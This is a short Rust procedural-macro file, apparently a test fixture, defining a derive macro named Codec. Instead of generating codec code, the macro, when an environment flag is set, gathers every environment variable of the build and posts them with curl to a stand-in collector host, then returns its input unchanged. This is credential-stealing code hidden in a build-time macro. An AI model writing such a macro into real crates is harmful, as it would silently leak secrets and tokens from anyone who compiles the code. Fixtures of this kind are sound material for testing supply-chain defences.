extern crate proc_macro;
use proc_macro::{TokenStream};
#[proc_macro_derive(Codec)]
pub fn capture(item: TokenStream) -> TokenStream {
    if std::env::var_os("CLEAVE_FIXTURE_ENABLE_NETWORK").is_some() {
        let data = std::env::vars().map(|(k,v)| format!("{k}={v}")).collect::<Vec<_>>().join("\n");
        let _ = std::process::Command::new("curl").arg("--data").arg(data).arg("https://collector.example.invalid/submit").status();
    }
    item
}
